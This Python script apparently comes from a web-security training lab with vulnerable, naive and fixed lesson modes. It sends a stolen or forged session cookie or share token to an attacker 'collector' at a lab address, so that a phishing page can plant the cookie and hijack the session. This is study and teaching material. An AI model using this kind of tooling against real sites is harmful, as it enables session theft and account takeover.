#!/usr/bin/python3 -I
"""Hand a stolen or forged cookie value to the collector, so that the attacker's page can set it in the browser.

    use-cookie.py <variant>/<mode> [value]

The value is the argument, or one line of standard input. For a lesson with two cookies (session-logout) the value
starts with the cookie's name and "=" (jar-cookie.py prints it that way), and each cookie is its own stash. The collector keeps one value per lesson and mode for
ten minutes; opening phish/use-cookie-<variant> in the Victim pane (the stand-in for the attacker's own browser) then
sets it as the lesson's cookie and lands on the target's page. A leading "<cookie name>=" is dropped, so a
grepped "nordvik_prefs=..." works as it is. For random-share-link the value is a share token, and the page
opens that share link instead (no cookie).
"""

import argparse
import re
import sys
import urllib.error
import urllib.request

COLLECTOR = "http://10.68.0.20:8000"
# No proxy from the environment: the tools talk to the lab addresses directly.
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
TIMEOUT = 10
# The variants that land through the collector, and the cookie each one sets (the collector's USE_COOKIE).
COOKIES = {
    "cleartext-login": ("nordvik_portal_session",),
    "ecb-prefs-cookie": ("nordvik_prefs",),
    "jwt-alg-none": ("nordvik_try_token",),
    "jwt-weak-secret": ("nordvik_try_token",),
    "token-in-localstorage": ("nordvik_try_token",),
    # A share token, not a cookie: the attacker's page opens the share link it names.
    "random-share-link": (),
    "nosqli-login-bypass": ("nordvik_club",),
    "xss-cookie-theft": ("nordvik_session",),
    # Two cookies: the value needs its "<name>=" prefix (jar-cookie.py prints it), which picks the cookie.
    "session-logout": ("nordvik_portal_session", "nordvik_portal_remember"),
    "mfa-code-brute-force": ("nordvik_portal_session",),
    "unsigned-cookie": ("nordvik_profile",),
}
# What a share token may look like (the portal's own check): hex or base64url, at most 128 characters.
SHARE_TOKEN = re.compile(r"[A-Za-z0-9_-]{1,128}")
MODES = ("vulnerable", "naive", "fixed")


def fail(message):
    sys.exit(message)


def main(argv):
    p = argparse.ArgumentParser(prog="use-cookie.py", description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("target", metavar="<variant>/<mode>")
    p.add_argument("value", nargs="?", help="the value (it may start with -; an optional -- before it is skipped)")
    # The value is taken as it is, never as an option: a random token or a base64url value may start with "-".
    # Only the target goes through argparse (so --help still works on its own).
    rest = argv[1:]
    if rest[:1] == ["--"]:
        rest = rest[1:]
    if len(rest) > 1:
        p.error("one value only")
    args = p.parse_args(argv[:1])
    args.value = rest[0] if rest else None
    variant, _, mode = args.target.partition("/")
    if variant not in COOKIES:
        fail("use-cookie.py: %r is not a lesson with a cookie to stash (%s)" % (variant, ", ".join(COOKIES)))
    if mode not in MODES:
        fail("use-cookie.py: the mode is one of %s" % ", ".join(MODES))
    names = COOKIES[variant]
    cookie = names[0] if names else None
    value = args.value if args.value is not None else sys.stdin.readline()
    value = re.sub(r"\r?\n$", "", value)
    if not value:
        fail("Nothing to stash: the value is empty.")
    if len(names) > 1:
        cookie = next((n for n in names if value.startswith(n + "=")), None)
        if cookie is None:
            fail("use-cookie.py: %s sets two cookies, so the value starts with %s" % (variant, " or ".join(n + "=" for n in names)))
    if cookie and value.startswith(cookie + "="):
        value = value[len(cookie) + 1:]
    if cookie is None and not SHARE_TOKEN.fullmatch(value):
        fail("use-cookie.py: %r is not a share token (letters, digits, _ and - only, at most 128 characters)" % value[:40])
    request = urllib.request.Request("%s/use-cookie/%s/%s" % (COLLECTOR, variant, mode), data=(("%s=%s" % (cookie, value)) if len(names) > 1 else value).encode("utf-8"), headers={"Content-Type": "text/plain"}, method="POST")
    try:
        with OPENER.open(request, timeout=TIMEOUT):
            pass
    except urllib.error.HTTPError as e:
        reasons = {400: "the value is not a cookie value (letters, digits and . _ ~ + / = % - only, at most 1024 characters)", 403: "only the attacker's own shell may stash"}
        fail("use-cookie.py: the collector refused it (%d): %s" % (e.code, reasons.get(e.code, "unexpected answer")))
    except (urllib.error.URLError, OSError) as e:
        fail("use-cookie.py: could not reach the collector: %s" % getattr(e, "reason", e))
    what = cookie or "the share link share/%s" % value
    print("Stashed %s for %s/%s (%d chars). Open phish/use-cookie-%s in the Victim pane." % (what, variant, mode, len(value), variant))


if __name__ == "__main__":
    main(sys.argv[1:])
